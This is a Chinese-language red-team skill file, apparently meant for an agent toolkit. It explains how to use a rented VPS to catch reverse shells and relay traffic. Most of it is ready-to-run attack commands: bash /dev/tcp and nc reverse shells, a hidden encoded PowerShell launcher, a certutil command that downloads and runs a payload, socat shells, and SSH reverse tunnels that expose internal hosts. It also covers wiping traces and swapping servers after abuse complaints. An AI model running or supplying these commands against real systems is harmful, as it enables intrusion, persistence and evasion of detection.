---
name: vps-reverse-shell
category: 突破与持久化
requires: [ssh]
env: [REDTEAM_VPS_HOST, REDTEAM_VPS_KEY]
summary: 用自建 VPS 做反弹 Shell 落地与中转：9000-9999 端口监听、非交互会话驱动、载荷投递、反向隧道
---

# vps-reverse-shell —— VPS 落地与中转

## 为什么需要 VPS 而不是本机

目标回连你本机要过 NAT/家宽封禁/动态 IP；VPS 有公网 IP、干净出口、随时可弃。
**核心原则：本机只做操作端，落地端在 VPS。**

## 先把 VPS 备好（一次性）

```bash
# 1) 专用低权用户，别用 root 接 shell
useradd -m -s /bin/bash op && passwd op

# 2) 只开需要的端口（9000-9999 给反弹，22 给管理）
#    ufw 示例
ufw allow 22/tcp
ufw allow 9000:9999/tcp
ufw enable

# 3) 密钥登录，禁密码
mkdir -p /home/op/.ssh && chmod 700 /home/op/.ssh
# 把本地公钥写进 authorized_keys，chmod 600
sed -i 's/^#*PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config
systemctl restart sshd

# 4) 每次会话一个专用目录，方便事后整个删掉
mkdir -p /home/op/ops/$(date +%F) && chmod 700 /home/op/ops
```

本地侧落库 VPS 信息（不用记在脑子里）：

```powershell
$env:REDTEAM_VPS_HOST = "op@203.0.113.10"
$env:REDTEAM_VPS_KEY  = "$env:USERPROFILE\.ssh\id_ops"
ssh -i $env:REDTEAM_VPS_KEY -o BatchMode=yes $env:REDTEAM_VPS_HOST "echo ok"
```

## 监听器

```bash
# 最简：nc（注意不同发行版参数不同，ncat 更稳）
nc -lvnp 9443

# 更稳：socat（支持多连接、可记日志）
socat -d -d TCP-LISTEN:9443,reuseaddr,fork FILE:/home/op/ops/shell-9443.log,creat,append

# 需要交互式 TTY：socat + pty
socat TCP-LISTEN:9443,reuseaddr,fork EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane
```

## 反向载荷（按目标环境选）

```bash
# Linux / bash
bash -i >& /dev/tcp/203.0.113.10/9443 0>&1
# 无 bash 时（sh + nc）
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.10 9443 >/tmp/f

# Windows / PowerShell（免引号地狱：base64 编码 -enc）
powershell -nop -w hidden -enc <BASE64>

# Windows / certutil 下载 payload（出网受限时）
certutil -urlcache -split -f http://203.0.113.10:9000/a.exe %TEMP%\a.exe && %TEMP%\a.exe

# Java 环境（WebShell 里最常用）
#   Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","bash -i >& /dev/tcp/IP/PORT 0>&1"});
```

## 非交互 shell 升级成可用 TTY

拿到 `sh-4.2$` 但 `Ctrl+C` 会断、`vi` 打不开时：

```bash
# 方案 1（有 python）
python3 -c 'import pty;pty.spawn("/bin/bash")'
# 然后 Ctrl+Z，本地执行：
stty raw -echo; fg
# 回车两次，再 export TERM=xterm

# 方案 2（有 script）
script -qc /bin/bash /dev/null

# 方案 3（只有 socat，且能出网反向）
# 目标：socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:203.0.113.10:9444
```

## 反向隧道（把内网端口拉到 VPS）

```bash
# 目标侧：把内网 10.0.0.5:8080 映射到 VPS 的 18080
ssh -i /tmp/k -N -R 18080:10.0.0.5:8080 op@203.0.113.10
# 无 ssh 客户端时：
#   chisel / frp / socat 任选，见 tai skill read chisel-tunnel 与 frp-tunnel

# VPS 侧验证
curl -s http://127.0.0.1:18080/ -o /dev/null -w '%{http_code}\n'
```

## 落库

```powershell
node E:\DSH\tai-kit\bin\tai.mjs tunnel add --kind ssh-reverse --port 18080 `
  --endpoint "VPS:18080 -> 10.0.0.5:8080" --note "经 shell 会话建立"
node E:\DSH\tai-kit\bin\tai.mjs evidence add-note "VPS 会话 log: /home/op/ops/shell-9443.log" --note "反弹会话记录"
```

## 收尾（务必做）

```bash
# VPS 侧一次性清干净
pkill -f 'socat.*9443'; pkill -f 'nc -lvnp'
rm -rf /home/op/ops/$(date +%F)
last -i | head            # 确认没有残留登录
```

**换 VPS 的判据**：出口 IP 被目标封了、或 VPS 供应商发来 abuse 工单。别硬撑，几十块钱的机器换一个最省事。
